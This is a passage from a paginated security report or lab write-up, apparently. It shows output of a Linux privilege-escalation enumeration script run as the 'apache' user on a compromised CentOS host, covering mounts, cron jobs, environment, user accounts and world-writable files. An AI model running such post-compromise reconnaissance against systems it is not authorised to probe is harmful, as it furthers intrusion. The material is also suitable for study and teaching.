  cgroup on /sys/fs/cgroup/perf_event type cgroup (rw,nosuid,nodev,noexec,relatime,perf_event)
  cgroup on /sys/fs/cgroup/blkio type cgroup (rw,nosuid,nodev,noexec,relatime,blkio)

## Page 177

pstore on /sys/fs/pstore type pstore (rw,nosuid,nodev,noexec,relatime)
  configfs on /sys/kernel/config type configfs (rw,relatime)
  debugfs on /sys/kernel/debug type debugfs (rw,relatime)
  tmpfs on /run type tmpfs (rw,nosuid,nodev,mode=755)
  /dev/sda1 on /boot type xfs (rw,relatime,attr2,inode64,noquota)
  /dev/mapper/centos-root on /tmp type xfs (rw,relatime,attr2,inode64,noquota)
  /dev/mapper/centos-root on /var/tmp type xfs (rw,relatime,attr2,inode64,noquota)
  tmpfs on /run/user/1004 type tmpfs
(rw,nosuid,nodev,relatime,size=101720k,mode=700,uid=1004,gid=1004)
  tmpfs on /run/user/0 type tmpfs (rw,nosuid,nodev,relatime,size=101720k,mode=700)
  binfmt_misc on /proc/sys/fs/binfmt_misc type binfmt_misc (rw,relatime)

[+] fstab entries
  #
  # /etc/fstab
  # Created by anaconda on Fri Feb 5 02:24:38 2016
  #
  # Accessible filesystems, by reference, are maintained under '/dev/disk'
  # See man pages fstab(5), findfs(8), mount(8) and/or blkid(8) for more info
  #
  /dev/mapper/centos-root /                xfs defaults      00
  UUID=2c61a40f-03ff-4807-94e6-394a9f730b25 /boot                  xfs defaults   00
  /dev/mapper/centos-swap swap                 swap defaults      00

[+] Scheduled cron jobs
  -rw-------. 1 root root 0 Jul 27 2015 /etc/cron.deny
  -rw-r--r--. 1 root root 451 Jun 9 2014 /etc/crontab
  /etc/cron.d:
  total 16
  drwxr-xr-x. 2 root root 20 Feb 5 2016 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  -rw-r--r--. 1 root root 128 Jul 27 2015 0hourly
  /etc/cron.daily:
  total 24
  drwxr-xr-x. 2 root root 62 Feb 5 2016 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  -rwxr-xr-x. 1 root root 332 Dec 3 2015 0yum-daily.cron
  -rwx------. 1 root root 180 Jul 31 2013 logrotate
  -rwxr-xr-x. 1 root root 618 Mar 17 2014 man-db.cron
  /etc/cron.hourly:
  total 20
  drwxr-xr-x. 2 root root 44 Feb 5 2016 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  -rwxr-xr-x. 1 root root 392 Jul 27 2015 0anacron
  -rwxr-xr-x. 1 root root 362 Dec 3 2015 0yum-hourly.cron
  /etc/cron.monthly:
  total 12
  drwxr-xr-x. 2 root root 6 Jun 9 2014 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  /etc/cron.weekly:
  total 12

## Page 178

drwxr-xr-x. 2 root root 6 Jun 9 2014 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..

[+] Writable cron dirs


[*] ENUMERATING USER AND ENVIRONMENTAL INFO...

[+] Logged in User Activity
  23:13:06 up 9:38, 0 users, load average: 0.08, 0.04, 0.05
  USER TTY FROM               LOGIN@ IDLE JCPU PCPU WHAT

[+] Super Users Found:
  root

[+] Environment
  PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin
  LC_MESSAGES=POSIX
  _=/usr/bin/env
  PWD=/var/tmp
  LANG=C
  NOTIFY_SOCKET=/run/systemd/notify
  SHLVL=9

[+] Root and current user history (depends on privs)

[+] Sudoers (privileged)

[+] All users
  root:x:0:0:root:/root:/bin/bash
  bin:x:1:1:bin:/bin:/sbin/nologin
  daemon:x:2:2:daemon:/sbin:/sbin/nologin
  adm:x:3:4:adm:/var/adm:/sbin/nologin
  lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
  sync:x:5:0:sync:/sbin:/bin/sync
  shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
  halt:x:7:0:halt:/sbin:/sbin/halt
  mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
  operator:x:11:0:operator:/root:/sbin/nologin
  games:x:12:100:games:/usr/games:/sbin/nologin
  ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
  nobody:x:99:99:Nobody:/:/sbin/nologin
  avahi-autoipd:x:170:170:Avahi IPv4LL Stack:/var/lib/avahi-autoipd:/sbin/nologin
  dbus:x:81:81:System message bus:/:/sbin/nologin
  polkitd:x:999:998:User for polkitd:/:/sbin/nologin
  tss:x:59:59:Account used by the trousers package to sandbox the tcsd
daemon:/dev/null:/sbin/nologin
  postfix:x:89:89::/var/spool/postfix:/sbin/nologin
  sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
  jerry:x:1003:1003:jerry:/var/jerry:/bin/bash
  systemd-bus-proxy:x:998:996:systemd Bus Proxy:/:/sbin/nologin

## Page 179

systemd-network:x:997:995:systemd Network Management:/:/sbin/nologin
  apache:x:48:48:Apache:/usr/share/httpd:/sbin/nologin
  mysql:x:27:27:MariaDB Server:/var/lib/mysql:/sbin/nologin
  otrs:x:1004:1004:OTRS user:/opt/otrs/:/bin/bash
  nginx:x:996:993:Nginx web server:/var/lib/nginx:/sbin/nologin

[+] Current User
  apache

[+] Current User ID
  uid=48(apache) gid=48(apache) groups=48(apache)

[*] ENUMERATING FILE AND DIRECTORY PERMISSIONS/CONTENTS...

[+] World Writeable Directories for User/Group 'Root'
  drwxrwxrwt 2 root root 40 May 7 2016 /dev/mqueue
  drwxrwxrwt 2 root root 40 May 7 2016 /dev/shm
  drwxrwxrwt 0 root root 6 May 7 2016 /tmp
  drwxrwxrwt 2 root root 68 Apr 9 23:13 /var/tmp

[+] World Writeable Directories for Users other than Root

[+] World Writable Files
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/blkio/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/perf_event/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/devices/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/cpuset/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/hugetlb/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/freezer/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/net_cls/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/memory/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/cpu,cpuacct/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 15:05 /sys/fs/cgroup/systemd/user.slice/user-0.slice/session-
c1.scope/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:01 /sys/fs/cgroup/systemd/user.slice/user-
0.slice/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/user-1004.slice/session-
2.scope/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/user-
1004.slice/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:57 /sys/fs/cgroup/systemd/system.slice/proc-sys-fs-
binfmt_misc.mount/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:30 /sys/fs/cgroup/systemd/system.slice/run-user-
0.mount/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 13:49 /sys/fs/cgroup/systemd/system.slice/run-user-
1004.mount/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/network.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/httpd.service/cgroup.event_control

## Page 180

--w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/mariadb.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/nginx.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/sshd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/tuned.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/postfix.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/polkit.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/wpa_supplicant.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/NetworkManager.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/rhel-
dmesg.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-user-
sessions.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/crond.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-update-
utmp.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/vmtoolsd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/dbus.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/rsyslog.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/firewalld.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-
logind.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/systemd-tmpfiles-
setup.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/auditd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/rhel-import-
state.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-
dm\x2d1.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-disk-by\x2duuid-
054ffeaa\x2da3e0\x2d4224\x2d873a\x2d09f2f3637e32.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-disk-by\x2did-
dm\x2duuid\x2dLVM\x2dhRG2tGhHAcnZ4w9h1RDIoPb5G5ACnTj9x3RTERI39lAktgPYJ1cQ5CfM7scfT
ew4.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-centos-
swap.swap/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/system.slice/dev-disk-by\x2did-
dm\x2dname\x2dcentos\x2dswap.swap/cgroup.event_control
